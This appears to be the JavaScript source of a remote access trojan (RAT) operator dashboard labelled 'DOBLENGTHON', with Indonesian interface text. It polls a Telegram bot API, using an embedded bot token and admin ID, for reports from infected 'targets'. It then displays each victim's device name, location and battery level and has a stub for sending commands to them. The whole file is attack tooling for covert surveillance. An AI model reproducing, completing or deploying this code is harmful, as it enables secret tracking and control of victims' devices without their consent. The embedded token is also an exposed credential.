// ============================================================
// DOBLENGTHON — RAT MONITOR (POLLING TELEGRAM)
// ============================================================

const BOT_TOKEN = "8730265051:AAHj9x90mE43axwcj5zvzUZ5fQQ7-mFvdFk";
const ADMIN_ID = 8835702964;
const API_URL = `https://api.telegram.org/bot${BOT_TOKEN}`;

let lastUpdateId = 0;
let targetData = { device: 'Menunggu...', location: '-', battery: '-', status: '🟡 Menunggu' };
let logContainer = document.getElementById('logContainer');

function addLog(message, type = '') {
    const entry = document.createElement('div');
    entry.className = `log-entry ${type}`;
    const time = new Date().toLocaleTimeString();
    entry.innerHTML = `<span class="time">[${time}]</span> ${message}`;
    logContainer.appendChild(entry);
    logContainer.scrollTop = logContainer.scrollHeight;
}

function sendCommand(command) {
    const msg = `🎯 *COMMAND: ${command.toUpperCase()}* dikirim ke target!`;
    fetch(`${API_URL}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chat_id: ADMIN_ID, text: msg, parse_mode: 'Markdown' })
    }).catch(() => {});
    addLog(`🎯 ${command.toUpperCase()} dikirim!`, 'info');
    document.getElementById('commandStatus').textContent = `✅ ${command.toUpperCase()} TERKIRIM!`;
    document.getElementById('commandStatus').style.color = '#00ff41';
    setTimeout(() => {
        document.getElementById('commandStatus').textContent = '⚡ Siap';
        document.getElementById('commandStatus').style.color = '#666';
    }, 3000);
}

async function checkMessages() {
    try {
        const url = `${API_URL}/getUpdates?offset=${lastUpdateId + 1}&timeout=30`;
        const res = await fetch(url);
        const data = await res.json();
        if (data.ok && data.result && data.result.length > 0) {
            data.result.forEach(update => {
                lastUpdateId = update.update_id;
                if (update.message && update.message.text) {
                    const text = update.message.text;
                    if (text.includes('TARGET TERHUBUNG') || text.includes('UPDATE TARGET')) {
                        const deviceMatch = text.match(/Device: (.+)/);
                        const locationMatch = text.match(/📍 (.+)/);
                        const batteryMatch = text.match(/🔋 (\d+)/);
                        if (deviceMatch) {
                            targetData.device = deviceMatch[1];
                            document.getElementById('targetStatus').textContent = `📱 ${targetData.device}`;
                        }
                        if (locationMatch) {
                            targetData.location = locationMatch[1];
                            document.getElementById('locationStatus').textContent = `📍 ${targetData.location}`;
                        }
                        if (batteryMatch) {
                            targetData.battery = batteryMatch[1];
                            document.getElementById('batteryStatus').textContent = `🔋 ${targetData.battery}%`;
                        }
                        targetData.status = '🟢 Online';
                        document.getElementById('connectionStatus').textContent = '🟢 Online';
                        document.getElementById('connectionStatus').style.color = '#00ff41';
                        addLog(`📱 ${targetData.device} | 📍 ${targetData.location} | 🔋 ${targetData.battery}%`);
                    }
                }
            });
        }
    } catch (e) { console.error(e); }
}

function init() {
    addLog('🕸️ RAT MONITOR STARTED', 'info');
    addLog('🔴 Menunggu target terhubung...', 'info');
    setInterval(checkMessages, 3000);
    setInterval(() => {
        document.getElementById('status').textContent = '🟢 ONLINE';
        document.getElementById('status').style.color = '#00ff41';
    }, 1000);
}
init();